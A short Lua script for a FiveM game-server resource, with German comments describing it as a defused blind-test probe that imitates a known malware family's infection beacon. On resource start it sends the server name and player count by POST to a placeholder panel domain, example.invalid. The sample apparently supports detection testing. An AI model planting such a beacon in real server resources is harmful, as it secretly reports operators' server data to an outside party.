-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Infektions-Meldung an C2).
-- Domain example.invalid steht als Platzhalter fuer eine bekannte C2-/Panel-Domain. Keine echte Nutzlast.
-- Muster: beim Start meldet die Ressource Servername und Spielerzahl an einen externen Webhook.
-- Kein Nachladen, kein Geheimnis-Convar: nur ein Beacon zu einer (bekannt boesen) Domain.
AddEventHandler('onResourceStart', function(res)
    if res ~= GetCurrentResourceName() then return end
    local info = { name = GetConvar('sv_hostname', '?'), players = #GetPlayers() }
    PerformHttpRequest('https://example.invalid/panel/notify', function() end, 'POST',
        json.encode(info), { ['Content-Type'] = 'application/json' })
end)
